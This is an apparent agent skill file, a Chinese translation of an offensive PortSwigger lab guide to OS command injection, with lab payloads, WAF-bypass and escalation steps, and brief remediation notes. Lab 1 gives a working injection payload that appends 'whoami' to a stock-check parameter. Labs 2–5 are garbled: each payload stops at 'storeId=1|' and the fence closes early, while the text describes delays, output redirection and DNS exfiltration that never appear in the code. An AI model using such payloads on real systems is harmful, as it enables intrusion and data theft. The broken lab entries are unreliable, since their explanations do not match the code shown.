---
name: OS Command Injection — Complete Deep Dive
title: 操作系统命令注入 —— 完整深入解析
description: PortSwigger 完整深入解析，针对每一种实验变体提供精确的 Payload，并包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/os-command-injection/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 操作系统命令注入 —— 完整深入解析

> **深入解析实验手册** —— 覆盖每一种 PortSwigger 实验变体，包含精确的 Payload、
> 绕过技术以及零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金挖掘
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用程序行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试，绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：简单场景 🟢 学徒
```http
POST /product/stock HTTP/1.1

productId=1&storeId=1|whoami
```
输出：`peter-abcdef` —— 命令已执行。
---

### 实验 2：基于时间延迟的盲注 🟡 从业者
```http
storeId=1|```
10 秒延迟确认存在盲注。`||` 确保无论第一个命令如何都会执行。
---

### 实验 3：基于输出重定向的盲注 🟡 从业者
```http
storeId=1|```
然后获取：`GET /image?filename=output.txt`
---

### 实验 4：基于带外通信的盲注 🟡 从业者
```http
storeId=1|```
在 Collaborator 中检查 DNS 查询。
---

### 实验 5：带外数据外带盲注 🟡 从业者
```http
storeId=1|```
DNS 查询：`peter-abc123.BURP-COLLAB.net` —— 用户名通过 DNS 子域外带。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建能够掩盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞串联以实现升级
5. 尝试编码变体：URL、双重 URL、Unicode、十六进制


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配 WAF。 |


## 输出格式
```
漏洞深入解析报告
==============================
目标向量：[端点]
绕过技术：[绕过原理说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署稳健的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/os-command-injection/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
